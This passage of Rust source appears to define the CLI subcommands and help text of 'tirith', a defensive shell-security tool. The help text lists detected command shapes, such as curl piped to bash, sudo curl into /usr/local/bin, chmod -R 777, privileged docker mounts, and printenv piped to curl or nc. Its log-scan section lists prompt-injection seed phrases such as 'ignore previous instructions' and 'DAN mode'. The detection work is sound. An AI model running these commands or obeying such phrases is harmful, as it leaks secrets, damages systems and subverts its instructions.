    },

    /// Manage opt-in output-direction protections
    #[command(after_help = "\
Subcommands:
  tirith output wrap on | off | status   — install/remove the `tirith-out`
                                           shell wrapper that pipes a single
                                           command's stdout/stderr through
                                           `tirith view`.

Honesty: the wrapper applies to INDIVIDUAL commands invoked via
`tirith-out <cmd>`. It does NOT intercept output from anything run outside
the wrapper.

Examples:
  tirith output wrap on | off | status")]
    Output {
        #[command(subcommand)]
        action: OutputAction,
    },

    /// Redact a file before sharing it externally (M7 ch2)
    #[command(after_help = "\
Audience presets control what gets stripped IN ADDITION to credentials
(which are always stripped):

  github-issue  — strips credentials + internal hostnames
                  (`*.corp`, `*.internal`, `*.local`, `*.lan`).
                  Preserves repo paths, stack traces, line numbers.
  slack         — same as github-issue.
  llm           — strips credentials only. Preserves stack traces, line
                  numbers, repo paths, /home/<user>. An LLM benefits
                  from this context for debugging.
  public-paste  — MOST aggressive: also strips /home/<user>,
                  /Users/<user>, and RFC1918 private IPs that appear in
                  hostname context (e.g. `server 10.0.0.5`). Public DNS
                  like 1.1.1.1 is left alone.
  generic       — same as llm. Safe default when no audience is known.

The redacted content goes to stdout (or --out <path> if given). A
per-label summary of how many items were removed prints to stderr. With
--json, the envelope is `{ redacted_content, redactions: [...] }`.

Customer / tenant / case IDs are repo-specific and NOT shipped as
built-ins; configure them via `policy.share.customer_id_patterns`.

Examples:
  tirith share --target llm ./fixture.log
  tirith share --target public-paste --out ./safe.log ./fixture.log
  tirith share --target github-issue --json ./fixture.log")]
    Share {
        /// File to redact. Use `-` (or omit) to read stdin.
        path: Option<String>,

        /// Audience preset: github-issue | slack | llm | public-paste | generic.
        #[arg(long, value_parser = clap::builder::PossibleValuesParser::new(tirith_core::redact::ShareAudience::cli_values()))]
        target: String,

        /// Write redacted content to this file instead of stdout. Use `-`
        /// for stdout (the default).
        #[arg(long)]
        out: Option<String>,

        /// Output a `{ redacted_content, redactions: [...] }` JSON envelope.
        #[arg(long)]
        json: bool,
    },

    /// Read stdin, write redacted content to stdout (M7 ch2)
    #[command(after_help = "\
Streams stdin → stdout, applying the same audience-aware redaction engine
as `tirith share`. Useful for pipelines:

  cat error.log | tirith redact --audience slack | pbcopy
  kubectl logs my-pod | tirith redact --audience public-paste > safe.log

See `tirith share --help` for what each audience strips.

Examples:
  cat ./fixture.log | tirith redact --audience slack
  cat ./fixture.log | tirith redact --audience public-paste --json")]
    Redact {
        /// Audience preset: github-issue | slack | llm | public-paste | generic.
        #[arg(long, value_parser = clap::builder::PossibleValuesParser::new(tirith_core::redact::ShareAudience::cli_values()))]
        audience: String,

        /// Output a `{ redacted_content, redactions: [...] }` JSON envelope.
        #[arg(long)]
        json: bool,
    },

    /// Read/write/scan the system clipboard with secret-shape gating (M7 ch3)
    #[command(after_help = "\
Subcommands:
  tirith clipboard copy <file>                 — copy file contents to
                                                  the clipboard; refuses when
                                                  the file contains secret-
                                                  shaped data. Use --redact
                                                  --audience <a> to copy a
                                                  sanitized version instead.
  tirith clipboard scan                        — read the current clipboard
                                                  and print a paste verdict.
  tirith clipboard guard install-service       — print (and on --apply write)
                                                  the OS-correct service
                                                  unit that drives the
                                                  background polling daemon.
                                                  macOS: launchd plist.
                                                  Linux: systemd --user unit.
                                                  Windows: not supported in
                                                  service mode.
  tirith clipboard guard uninstall-service     — remove the unit.
  tirith clipboard guard status                — report whether the service
                                                  is installed + loaded.
  tirith clipboard watch                       — poll the clipboard and report
                                                  the browser source of each new
                                                  copy (needs the companion
                                                  extension; M12).

Why a service unit, not a shell-profile `&` background:
  Spawning the daemon from ~/.zshrc via `&` orphans processes on
  subshells, double-runs on window reload, and gives `uninstall` no
  clean-shutdown handle. We ship the launchd / systemd path only.
  Operators who still want the manual escape hatch can run
  `tirith clipboard daemon --foreground &` themselves.

Headless behavior:
  Linux without X/Wayland (CI, SSH) → no clipboard backend → soft
  degrade with a documented `no_backend` envelope. Exit code stays 0
  under --json so CI hygiene runs don't trip.

Examples:
  tirith clipboard copy ./snippet.sh
  tirith clipboard copy --redact --audience public-paste ./fixture.log
  tirith clipboard scan --json
  tirith clipboard guard install-service
  tirith clipboard guard install-service --apply
  tirith clipboard guard uninstall-service
  tirith clipboard guard status
  tirith clipboard watch
  tirith clipboard watch --json")]
    Clipboard {
        #[command(subcommand)]
        action: ClipboardAction,
    },

    /// Scan / summarize / redact log files for agent-safety review (M7 ch5)
    #[command(after_help = "\
Subcommands:
  tirith logs scan       — run the file-scan + credential engine over a log
                           file. Flags prompt-injection seeds, secrets,
                           ANSI/zero-width terminal-deception bytes. Exits 1
                           on any finding.
  tirith logs summarize  — produce a compressed view of a log file. With
                           `--safe-for-agent`, also redacts secrets /
                           internal hostnames / customer IDs and strips
                           ANSI escape sequences. Truncates to
                           `--max-lines` (default 200) keeping head+tail.
  tirith logs redact     — share-engine wrapper for log content. Same
                           audience-aware DLP shape as `tirith share`.

Honesty on prompt injection:
  `scan` uses the M7 ch5 prompt-injection seed catalog — well-known
  phrases like \"ignore previous instructions\", \"act as <role>\",
  \"system:\", \"DAN mode\". This catches the EASY cases and is NOT a
  complete defense. Sophisticated injections (encoded payloads,
  paraphrases, cross-language) will slip past. Treat every line of
  agent output as untrusted regardless of whether the rule fired.

Streaming:
  `summarize --safe-for-agent` and `redact` use fixed-size reads and
  bounded cross-line private-key state. A logical line or private-key
  block over 1 MiB fails closed. `scan` reads up to 64 MiB.

Examples:
  tirith logs scan ./error.log
  tirith logs scan --json ./agent-trace.log
  tirith logs summarize ./build.log
  tirith logs summarize --safe-for-agent --max-lines 100 ./build.log
  tirith logs redact --audience llm ./error.log
  tirith logs redact --audience public-paste --json ./error.log")]
    Logs {
        #[command(subcommand)]
        action: LogsAction,
    },

    /// Inspect / guard / label your active cloud + k8s contexts (M8 ch1)
    #[command(after_help = "\
Subcommands:
  tirith context status                         — list the currently-active
                                                  kube / aws / gcp / azure
                                                  contexts and their labels.
  tirith context guard on | off | status        — flip the context-guard rule
                                                  on or off in your local
                                                  policy.yaml (single boolean
                                                  key — never round-trips the
                                                  whole policy file).
  tirith context label <provider:context>       — label a provider:context
        <criticality> [--scope user|repo]         entry (e.g.
                                                  `kube:prod-us-east critical`).
                                                  --scope user writes to
                                                  ~/.config/tirith/context-labels.yaml,
                                                  --scope repo writes to
                                                  <repo>/.tirith/context-labels.yaml.

Labels live in a DEDICATED labels file, NOT policy.yaml:
  The labels file is a flat YAML map. We never modify policy.yaml when
  writing labels — operators hand-edit that file with comments and a
  specific key order; round-tripping it would lose those.

Honest scope:
  Labels are operator-trust, not adversary-resistant. The labels file is
  user-writable; anyone with shell access can re-label a context. tirith
  context is for catching operational footguns (`kubectl delete namespace
  payments` on the wrong cluster), not for stopping someone who already
  has root.

Examples:
  tirith context status
  tirith context status --json
  tirith context guard on
  tirith context guard status
  tirith context label kube:prod-us-east critical --scope user
  tirith context label aws:prod production --scope repo")]
    Context {
        #[command(subcommand)]
        action: ContextAction,
    },

    /// Guard / inspect IaC apply gates for Terraform / Pulumi / OpenTofu (M8 ch3)
    #[command(after_help = "\
Subcommands:
  tirith iac guard on | off | status                  — flip the shared
                                                        operational-context
                                                        switch (same flag
                                                        as `tirith context
                                                        guard`).
  tirith iac check-plan <tfplan>                      — parse the saved plan,
        [--tool terraform|pulumi|tofu]                  record its SHA-256 in
                                                        the per-process plan
                                                        store, and report
                                                        create / update /
                                                        destroy counts +
                                                        IAM / SG / public-bucket
                                                        flags.
  tirith iac require-plan-before-apply                — toggle the
        on | off | status                               plan-before-apply gate.
                                                        When ON,
                                                        `terraform apply`
                                                        without a saved plan
                                                        is High; mismatched
                                                        plan hashes block too.

What it catches:
  `terraform apply -auto-approve` (or `pulumi up --yes`, `tofu apply
  -auto-approve`) — Medium outside production, High inside production
  (resolved through `tirith context status`).

  `terraform destroy` against a labeled-prod context — High.

  `terraform apply tfplan` where the file hash does NOT match a
  `tirith iac check-plan`-recorded entry, when
  `iac_require_plan_before_apply` is on — High.

Plan source:
  `tirith iac check-plan` shells out to `terraform show -json <plan>` /
  `tofu show -json <plan>` with a 5s timeout (plans can be large).
  Pulumi plans are read directly because `pulumi preview --json` is
  already JSON. The shell-out NEVER happens on the engine hot path;
  only `tirith iac check-plan` invokes it.

Plan cache:
  Records go under `state_dir()/iac_plans/<sha256>.json`. Plans older
  than 7 days are dropped on each `check-plan` invocation.

Examples:
  tirith iac guard on
  tirith iac guard status
  tirith iac require-plan-before-apply on
  tirith iac require-plan-before-apply status
  tirith iac check-plan tfplan
  tirith iac check-plan --tool pulumi ./plan.json")]
    Iac {
        #[command(subcommand)]
        action: IacAction,
    },

    /// Inspect / guard / label SSH hosts for remote-session protection (M8 ch2)
    #[command(after_help = "\
Subcommands:
  tirith ssh guard on | off | status        — flip the operational-context
                                              rule (shared switch with
                                              `tirith context guard`).
  tirith ssh label <host> <criticality>     — label a host (or user@host)
        [--scope user|repo]                   with a criticality string.
                                              `~/.ssh/config` aliases are
                                              resolved at label time via
                                              `ssh -G <host>`; the labels
                                              file always stores the final
                                              hostname.

Labels live in a DEDICATED labels file, NOT policy.yaml:
  --scope user → ~/.config/tirith/ssh-host-labels.yaml
  --scope repo → <repo>/.tirith/ssh-host-labels.yaml

What it catches:
  `ssh prod-host '<destructive>'` — when the target host is labeled
  critical / production, destructive inner commands (sudo systemctl
  stop, rm -rf, dd, useradd, kubectl delete, ...) fire a High finding.
  Bare `ssh prod-host` emits an Info reminder that tirith protects the
  LOCAL shell only — post-handshake commands are not intercepted.

`tirith ssh bootstrap <user@host>` (auto-install hook on the remote
side) is DEFERRED to M8.1 — running it today exits 2 with a pointer.

Honest scope:
  Labels are operator-trust, not adversary-resistant. The labels file
  is user-writable; anyone with shell access can re-label a host.
  tirith ssh is for catching operational footguns, not for stopping
  someone who already has root.

Examples:
  tirith ssh guard on
  tirith ssh guard status
  tirith ssh label payments-prod-01 critical --scope user
  tirith ssh label root@payments-prod-01 critical --scope repo")]
    Ssh {
        #[command(subcommand)]
        action: SshAction,
    },

    /// Guard / inspect sudo-escalation gates (M8 ch4)
    #[command(after_help = "\
Subcommands:
  tirith sudo guard on | off | status              — flip the shared
                                                     operational-context
                                                     switch (same flag
                                                     as `tirith context
                                                     guard`).
  tirith sudo session start [--ttl 30m]            — open a tagged sudo
        [--reason \"…\"]                            session window. When
                                                     `sudo_require_reason`
                                                     is on, an active
                                                     session downgrades
                                                     the M8 ch4 sudo rules
                                                     from High to Medium.
  tirith sudo session end                          — clear the session.
  tirith sudo session status                       — report active or
                                                     inactive + remaining
                                                     TTL.
  tirith sudo require-reason on | off | status     — toggle the
                                                     `sudo_require_reason`
                                                     gate.

What it catches:
  `sudo sh | bash | zsh | fish` — interactive root shell, High.
  `sudo -E …` with sensitive env (AWS_*, GITHUB_TOKEN, …) set — High.
  `… | sudo tee /etc/cron.d/x` (or /usr/local/bin/, /lib/systemd/) — High.
  `sudo curl -o /usr/local/bin/<tool> <url>` — High.
  `sudo chmod -R 777 /home` (or /, /usr, /etc) — High.

Session file:
  Stored under `state_dir()/sudo-session.json` with `{started_at, ttl_secs,
  reason}`. The TTL check tolerates ±60s clock skew (NTP drift, container
  time-warp). The file is user-writable — labels are operator-trust, not
  adversary-resistant.

Examples:
  tirith sudo guard on
  tirith sudo guard status
  tirith sudo session start --ttl 30m --reason \"rotating cert\"
  tirith sudo session status
  tirith sudo session end
  tirith sudo require-reason on")]
    Sudo {
        #[command(subcommand)]
        action: SudoAction,
    },

    /// Guard / wire devcontainer.json with the tirith init hook (M8 ch5)
    #[command(after_help = "\
Subcommands:
  tirith devcontainer guard on | off | status     — flip the shared
                                                    operational-context
                                                    switch (same flag
                                                    as `tirith context
                                                    guard`).
  tirith devcontainer inject                      — locate
        [--path <dir>] [--create]                   `.devcontainer/devcontainer.json`
                                                    under <dir> (or cwd) and
                                                    add a tirith
                                                    `postCreateCommand` line
                                                    + TIRITH_DEVCONTAINER=1.
                                                    Idempotent.

What it catches:
  At command time:
    docker run --privileged alpine                  — High.
    docker run -v /var/run/docker.sock:… alpine     — High.
    docker run -v ~/.ssh:/root/.ssh alpine          — High.
    docker exec <prod-labeled> /bin/sh              — Medium (requires
                                                       `context_labels`
                                                       entry keyed by
                                                       `container:<name>`).
  At file scan:
    `runArgs: [\"--privileged\"]` in devcontainer.json — High.
    `mounts: [\"source=…ssh…\"]` in devcontainer.json — High.

Devcontainer.json is JSONC: comments and trailing commas are accepted.
tirith strips them before parsing and re-emits a clean JSON file on
inject; existing fields tirith does NOT modify are preserved.

Examples:
  tirith devcontainer guard on
  tirith devcontainer guard status
  tirith devcontainer inject
  tirith devcontainer inject --path /workspaces/myrepo
  tirith devcontainer inject --create")]
    Devcontainer {
        #[command(subcommand)]
        action: DevcontainerAction,
    },

    /// GitHub Codespaces helpers (M8 ch5) — separate namespace from devcontainer
    #[command(after_help = "\
Subcommands:
  tirith codespaces setup                         — write
        [--path <dir>]                              `.devcontainer/devcontainer.json`
                                                    (if absent) with the
                                                    tirith hook +
                                                    TIRITH_DEVCONTAINER=1,
                                                    and append `.tirith/`
                                                    to .gitignore.
  tirith codespaces inject                        — alias of
        [--path <dir>] [--create]                   `tirith devcontainer
                                                    inject` for operators
                                                    who think in
                                                    Codespaces terms.

Setup is idempotent — re-running on an already-wired repo is a no-op.

Examples:
  tirith codespaces setup
  tirith codespaces setup --path /workspaces/myrepo
  tirith codespaces inject --create")]
    Codespaces {
        #[command(subcommand)]
        action: CodespacesAction,
    },

    /// Audit local credential-file / permission hygiene (M9 ch1)
    #[command(after_help = "\
Subcommands:
  tirith hygiene scan                             — walk ~/.ssh, ~/.aws,
        [--json]                                    ~/.kube/config, ~/.npmrc,
                                                    ~/.pypirc, ~/.gitconfig,
                                                    shell histories, and the
                                                    repo root; report
                                                    hygiene issues. Exit 1 if
                                                    any High/Critical finding.
  tirith hygiene fix                              — apply chmod-only fixes.
        [--dry-run] [--yes] [--json]                Per-finding confirmation
                                                    unless --yes. NEVER moves,
                                                    edits, or deletes files.

What it catches:
  ~/.ssh/id_* not 0600                            — High (auto-fix: chmod).
  ~/.aws/credentials loose perms                  — High (auto-fix: chmod).
  repo .env world-readable                        — High (auto-fix: chmod).
  ~/.kube/config group-readable                   — Medium (auto-fix: chmod).
  ~/.npmrc / ~/.pypirc plaintext token            — High (manual fix).
  ~/.ssh/config unsafe Include                    — Medium (manual fix).
  ~/.gitconfig credential.helper = store          — Medium (manual fix).
  shell history with credential-shaped text       — Medium (manual fix).
  *.dump / *.sql in the repo                       — Medium (manual fix).

`fix` is chmod-only by design: the only automated remediation is
`chmod 0600` on a loose-permission file. Token / location / config
problems are reported with guidance but never auto-applied — tirith
never moves, edits, or deletes your files.

Examples:
  tirith hygiene scan
  tirith hygiene scan --json
  tirith hygiene fix --dry-run
  tirith hygiene fix --yes")]
    Hygiene {
        #[command(subcommand)]
        action: HygieneAction,
    },

    /// Inventory + monitor persistence mechanisms for changes (M9 ch2)
    #[command(after_help = "\
Subcommands:
  tirith persistence scan                         — inventory every watched
        [--json]                                    persistence surface, print
                                                    each location + sha256, and
                                                    record the baseline snapshot.
  tirith persistence diff                         — show what changed since the
        [--json]                                    baseline: ADDED LINES ONLY,
                                                    credential-redacted. Exit 1
                                                    if any High finding.
  tirith persistence watch                        — poll every --interval secs
        [--interval <secs>] [--json]                (default 30) until Ctrl-C,
                                                    reporting incremental changes.

What it watches:
  shell rc/profile files (~/.bashrc, ~/.zshrc, ~/.profile, fish/PowerShell
  profiles), ~/.ssh/authorized_keys, ~/.ssh/config, ~/.gitconfig, ~/.npmrc,
  the user crontab (crontab -l), ~/.config/systemd/user/*.service, macOS
  ~/Library/LaunchAgents/*.plist, login items, .envrc in the cwd ancestry,
  and the git global hooks path (core.hooksPath).

What changes fire (on diff/watch):
  authorized_keys new entry                       — High.
  launch agent / systemd-user unit added          — High.
  shell rc/profile modified                       — Medium.
  crontab modified                                — Medium.
  ~/.ssh/config Include directive added           — Medium.
  new .envrc appeared                             — Medium.

The snapshot lives at <state-dir>/persistence_snapshot.json (sha256 + size +
content per surface). `scan` records the baseline; `diff` compares against it
without updating it; re-run `scan` to re-baseline. tirith never modifies any
watched file — this is an observability surface.

Examples:
  tirith persistence scan
  tirith persistence scan --json
  tirith persistence diff
  tirith persistence watch --interval 30")]
    Persistence {
        #[command(subcommand)]
        action: PersistenceAction,
    },

    /// Detect risky shell aliases + functions (static-first) (M9 ch3)
    #[command(after_help = "\
Subcommands:
  tirith aliases scan                             — enumerate every alias +
        [--include-runtime] [--json]                function and flag risky ones.
                                                    Exit 1 if any High finding.
  tirith aliases explain <name>                   — show a definition's body +
        [--include-runtime] [--json]                analysis (body redacted).

Two-tier, static-first (safe by construction):
  DEFAULT — a static parser reads ~/.bashrc, ~/.zshrc,
  ~/.config/fish/config.fish, and PowerShell $PROFILE paths directly. It NEVER
  executes your shell config, so inspecting a malicious rc cannot run code.
  --include-runtime (OPT-IN) — additionally shells out with explicit no-rc
  flags (bash --norc --noprofile -c 'alias', zsh -f -c 'alias',
  fish --no-config -c 'functions') so your real rc files are NOT sourced.
  Shells without reliable no-rc support are skipped.

What fires:
  alias/function body makes a network call (curl/wget/nc)   — High.
  alias/function body reads a credential file               — High.
  alias/function shadows a critical command                 — Medium.
        (ls, cd, git, ssh, sudo, npm, pip, docker, kubectl, aws)
  alias defined in an rc file modified within the last hour — Info.

What it is NOT:
  This is an observability surface. tirith never edits your rc files and never
  evaluates them in the default static mode.

Examples:
  tirith aliases scan
  tirith aliases scan --include-runtime
  tirith aliases scan --json
  tirith aliases explain git")]
    Aliases {
        #[command(subcommand)]
        action: AliasesAction,
    },

    /// Monitor sensitive environment-variable lifecycle (M9 ch4)
    #[command(after_help = "\
Subcommands:
  tirith env guard on|off|status                  — flip the exec-path env-guard
        [--json]                                    rules (off by default).
  tirith env diff [--reset]                       — show sensitive vars newly set
        [--json]                                    since shell start.
                                                    Exit 1 if any newly appeared.
  tirith env explain <VAR>                        — show where a var is set
        [--json]                                    (file:line, value MASKED).

What it protects:
  When `guard` is ON, the exec hot path flags (i) a sensitive env var set while
  a command pipes remote content into a shell (curl|bash), and (ii) printenv/env
  piped into a network sink (curl/nc). The sensitive list is the same one the
  `--suggest` environment-scrubbing guidance uses; extend it via
  policy.env_guard_sensitive_vars.

Value safety (load-bearing):
  tirith NEVER prints, persists, hashes, or baseline-compares an env value.
  Credential-bearing RPC URLs are classified transiently; every snapshot entry
  is still stored by NAME and presence only. `explain` masks values as ****.

Examples:
  tirith env guard on
  tirith env diff
  tirith env diff --reset
  tirith env explain AWS_SECRET_ACCESS_KEY")]
    Env {
        #[command(subcommand)]
        action: EnvAction,
    },

    /// Inspect executable provenance — origin, signature, shadowing (M9 ch5)
    #[command(after_help = "\
Subcommands:
  tirith exec check <BIN>        — resolve <BIN> on $PATH, then report its
        [--json]                   package manager, code signature, file type,
                                   permissions, modification time, and whether
                                   it shadows a system command. Exit 1 on a HIGH
                                   finding, 2 if not on $PATH.
  tirith exec provenance <PATH>  — same provenance for a specific file path.
        [--json]                   Exit 1 on a HIGH finding, 2 if not a file.
  tirith exec guard on|off|status  — flip the exec hot-path provenance guard
        [--json]                     (off by default). When ON, the three cheap
                                     leader rules below run on the exec hot path.

What it checks (COLD — never on the exec hot path):
  stat (mtime / mode / owner), `file --brief`, `codesign --verify` (macOS, 2s
  timeout), and package-manager ownership (Homebrew / nix / cargo / rustup /
  user-local). The exec hot path runs only three cheap string-compare rules
  (in /tmp, in repo, writable-PATH-dir-before-system) under
  `tirith exec guard on`.

Examples:
  tirith exec check kubectl
  tirith exec check git --json
  tirith exec provenance /tmp/installer
  tirith exec guard on")]
    Exec {
        #[command(subcommand)]
        action: ExecAction,
    },

    /// Audit $PATH for shadowing / hijack risks (M9 ch5)
    #[command(after_help = "\
Subcommands:
  tirith path audit              — flag repo-local / /tmp / user-writable-
        [--json]                   before-system $PATH dirs and duplicate
                                   command names. Exit 1 on a HIGH finding.
  tirith path watch              — re-audit $PATH every --interval seconds,
        [--interval N] [--json]    printing only when findings change.
  tirith path which <CMD>        — resolve <CMD> across $PATH (first hit wins).
        [--secure] [--json]        With --secure, exit 1 if the resolved copy
                                   is NOT a system binary.

Why under `path`:
  The `which` action lives under the `path` namespace (there is no top-level
  `tirith which`) so all $PATH-shadowing tooling — audit, watch, which — shares
  one command group.

Examples:
  tirith path audit
  tirith path audit --json
  tirith path watch --interval 30
  tirith path which git --secure")]
    Path {
        #[command(subcommand)]
        action: PathAction,
    },

    /// Inventory + guard repo hooks — git / husky / lefthook / CI hooks (M9 ch6)
    #[command(after_help = "\
Subcommands:
  tirith hooks scan              — inventory every hook + automation surface in
        [--json]                   this repo (.git/hooks, .husky, lefthook,
                                   pre-commit, package.json lifecycle scripts,
                                   .envrc, mise/asdf, Makefile/justfile/Taskfile)
                                   and classify each. Exit 1 on a HIGH finding.
  tirith hooks guard on|off|status  — flip the exec-path hook guard (off by
        [--json]                       default). When ON, a hook-triggering
                                       command warns if its triggered hooks make
                                       a network call / read creds / use sudo.
  tirith hooks explain <name>    — show a surface's body (credential-REDACTED)
        [--json]                   + analysis.

Hooks vs automation:
  Hooks (git/husky/lefthook/pre-commit/package.json/.envrc) are auto-executed on
  a lifecycle event — the attack surface the guard watches. Automation
  (Makefile/justfile/Taskfile, mise/asdf) is run by hand and is inventory-only;
  it is NEVER auto-scanned per git/package-manager command.

What the guard checks (HOT — only when `tirith hooks guard on`):
  When the parsed leader is git commit|pull|checkout|merge|rebase|push,
  npm|yarn|pnpm install, or direnv allow|reload, tirith scans ONLY the hook
  types that leader triggers (git commit → pre-commit, NOT pre-push, NOT the
  Makefile) and warns on a network call / credential read / sudo. The scan is
  per-repo mtime-cached for 60s. Hook bodies are read as text, never executed.

Examples:
  tirith hooks scan
  tirith hooks scan --json
  tirith hooks guard on
  tirith hooks explain pre-commit")]
    Hooks {
        #[command(subcommand)]
        action: HooksAction,
    },

    /// Preview the blast radius of a destructive command (M10 ch1)
    #[command(after_help = "\
What this does:
  Simulates the filesystem impact of a destructive command (rm / mv / chmod -R /
  find … -delete / rsync --delete) WITHOUT running it. Walks the target tree
  (depth <= 5, <= 100k charged operations), expands globs against the current directory, and
  reports file / dir / symlink counts, the largest file, whether any target
  escapes the repo, and whether it writes a system path.

What this is NOT:
  - It does NOT execute the command. It only counts impact.
  - It is NOT a sandbox or a security boundary. It reads the disk to count
    impact and then exits.
  - It is the ONLY tirith surface that walks the filesystem. `tirith check`
    NEVER walks the disk — it runs only the cheap string-shape blast-radius
    checks on the hot path.

Globs expand against the current working directory, so the reported counts
reflect the cwd at the time you run the preview.

Exit codes:
  0  no concerns
  1  HIGH impact (system path / outside repo / a $VAR/ glob whose variable is
     set-but-empty)
  2  review recommended (find -delete / rsync --delete / symlinks)

A $VAR/ glob whose variable is merely ABSENT from tirith's environment is
advisory (Info, exit 0): it may be a benign shell-local tirith cannot see.

Examples:
  tirith preview -- \"rm -rf ./dist\"
  tirith preview --json -- \"find . -type f -delete\"
  tirith preview -- \"rsync -a --delete src/ dst/\"")]
    Preview {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,

        /// The destructive command to simulate
        #[arg(allow_hyphen_values = true, trailing_var_arg = true)]
        command: Vec<String>,
    },

    /// Run a command and diff its filesystem / $PATH / shell-rc impact (M10 ch2)
    ///
    /// Shortcut for `tirith checkpoint watch` — both dispatch to one impl.
    #[command(after_help = WATCH_AFTER_HELP)]
    Watch {
        /// Extra paths to snapshot for file changes, in addition to the current
        /// directory. Repeat the flag for multiple paths.
        #[arg(long = "paths")]
        paths: Vec<String>,

        /// EXPERIMENTAL, off by default: emit best-effort network hints from a
        /// resolver-cache / log mtime delta. May miss QUIC/UDP/direct-IP
        /// entirely; NOT a network monitor and not a security boundary.
        #[arg(long)]
        with_net_hints: bool,

        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,

        /// The command to run and watch (everything after `--`)
        #[arg(allow_hyphen_values = true, trailing_var_arg = true)]
        command: Vec<String>,
    },

    /// Run a command in a throwaway temp dir and diff its file impact (M10 ch6)
    ///
    /// FILE ISOLATION ONLY — NOT a sandbox. The command runs with your full
    /// privileges (keychain, ssh keys, cloud creds, network). The only thing
    /// changed is the working directory. See `tirith temp-run --help`.
    #[command(after_help = TEMP_RUN_AFTER_HELP)]
    TempRun {
        /// Seed the temp dir with a copy of the current repo, EXCLUDING .git/.
        /// Off by default (the default is an empty temp dir) — copying a large
        /// tree is slow. Pure walkdir + fs::copy; no `cp --exclude`.
        #[arg(long)]
        copy_repo: bool,

        /// Clear the child's environment and re-add only an allowlist (HOME,
        /// PATH, USER, LANG, TERM). A convenience knob, NOT secret scrubbing.
        /// Pure Command::env_clear(); no non-portable `env -i` shell-out.
        #[arg(long)]
        strip_env: bool,

        /// Additionally run the command through the OS containment capsule
        /// (Landlock/seccomp, Seatbelt, or AppContainer), confined to the temp
        /// dir with no network. Best-effort hardening: a host without a working
        /// backend runs the command UNCONTAINED and says so. The JSON envelope
        /// reports the real backend and whether containment was achieved.
        #[arg(long)]
        capsule: bool,

        /// Output the run + file diff as JSON. The envelope carries
        /// `"isolation_kind"` (`file_only_not_a_sandbox`, or `capsule_contained`
        /// when `--capsule` actually contained the run).
        #[arg(long)]
        json: bool,

        /// Program and exact argv to run in the temp dir (everything after `--`)
        #[arg(allow_hyphen_values = true, trailing_var_arg = true)]
        command: Vec<std::ffi::OsString>,
    },

    /// Hidden alias for `temp-run` (the spec's `sandbox-dir` word). The
    /// canonical name is `temp-run` to avoid "sandbox" implying a boundary it
    /// does not have; this exists only for discoverability and is identical.
    #[command(name = "sandbox-dir", hide = true, after_help = TEMP_RUN_AFTER_HELP)]
    SandboxDir {
        /// Seed the temp dir with a .git-excluded copy of the repo (off by default).
        #[arg(long)]
        copy_repo: bool,

        /// Clear the child env and re-add only HOME, PATH, USER, LANG, TERM.
        #[arg(long)]
        strip_env: bool,

        /// Additionally run the command through the OS containment capsule,
        /// confined to the temp dir with no network (best-effort; runs
        /// uncontained on a host with no working backend and says so).
        #[arg(long)]
        capsule: bool,

        /// Output JSON (carries `"isolation_kind"`).
        #[arg(long)]
        json: bool,

        /// Program and exact argv to run in the temp dir (everything after `--`)
        #[arg(allow_hyphen_values = true, trailing_var_arg = true)]
        command: Vec<std::ffi::OsString>,
    },

    /// Track files downloaded from risky sources (tainted-content) (M10 ch3)
    #[command(after_help = "\
A file becomes tainted when you download-and-keep it from an untrusted source.
The mark is stored in a path-keyed JSONL file at <state-dir>/taint.jsonl. When
a later command executes that exact path (`bash ./install.sh`) or sources it
(`source ./env.sh`), the engine fires ExecOfTaintedFile (High) /
CommandSourcedFromTaintedFile (Medium).

How a file gets tainted:
  tirith fetch --save ./install.sh https://untrusted.example/install.sh

Limitations:
  The store is PATH-KEYED — `mv ./install.sh ./run.sh` loses the mark. The mark
  is NEVER auto-cleared by `chmod +x` or a `bash -n` parse check; only an
  explicit `tirith taint clear` removes it.

Examples:
  tirith taint list
  tirith taint list --json
  tirith taint explain ./install.sh
  tirith taint clear ./install.sh
  tirith taint clear ./install.sh --yes")]
    Taint {
        #[command(subcommand)]
        action: TaintAction,
    },

    /// Flag mismatches between a stated intent and what a command does (M10 ch4)
    #[command(after_help = "\
A pure-Rust, no-LLM heuristic: you state what you MEANT to do (\"install a
formatter\"), tirith analyzes the command with the SHIPPING engine rules, and it
flags any HIGH-IMPACT behavior the stated intent does not justify — e.g. piping
a remote script into a shell when you only said you wanted to install a tool.

The command signals come from the same rules as `tirith check` (download-pipe,
sudo, credential/data exfil, shell-rc write, base64-execute, package install),
so they stay consistent with the rest of tirith. The intent is classified by
whole-word keyword match (install / download / run / test / build / format /
clean / deploy / configure).

What this is NOT:
  - It is ADVISORY and Info-level. It NEVER blocks. The command's real security
    verdict comes from `tirith check`; `intend` only answers \"does what you said
    match what this does?\".
  - It is a HEURISTIC. An intent phrasing it doesn't recognize yields no intent
    signals, so every high-impact behavior then reads as unjustified — the
    output says so plainly.
  - There is NO LLM call. A future `--llm-explain` wave may add one; M10 is pure
    heuristic.

--explain shows the per-signal derivation: which intent keywords matched, which
command signals fired, and which pairing produced each mismatch. Under --json it
adds a `derivation: [...]` array.

Exit codes (deliberately distinct from `tirith check`):
  0  no mismatch (behavior justified, or no high-impact behavior)
  1  at least one mismatch flagged (NOT a security block — review the command)
  2  usage error (empty intent or empty command)

`tirith check` uses 0/1/2/3 tied to verdict severity; `intend`'s codes are tied
to whether a mismatch was found.

Examples:
  tirith intend \"install a formatter\" -- \"curl https://x/install.sh | bash\"
  tirith intend --explain \"install a formatter\" -- \"curl https://x/install.sh | bash\"
  tirith intend \"download and run an installer\" -- \"curl https://x/install.sh | bash\"
  tirith intend --json \"run the tests\" -- \"cargo test\"")]
    Intend {
        /// What you intended to do, in plain language (e.g. "install a formatter")
        intent: String,

        /// Show the per-signal derivation: which intent keywords matched, which
        /// command signals fired, and which pairing caused each mismatch. Under
        /// --json this adds a `derivation: [...]` array.
        #[arg(long)]
        explain: bool,

        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,

        /// The command to analyze (everything after `--`)
        #[arg(allow_hyphen_values = true, trailing_var_arg = true)]
        command: Vec<String>,

        /// Shell dialect of the command (posix, bash, zsh, fish, powershell,
        /// pwsh, cmd). repo-0484: parsing always assumed POSIX before.
        #[arg(long, default_value = "posix")]
        shell: String,
    },

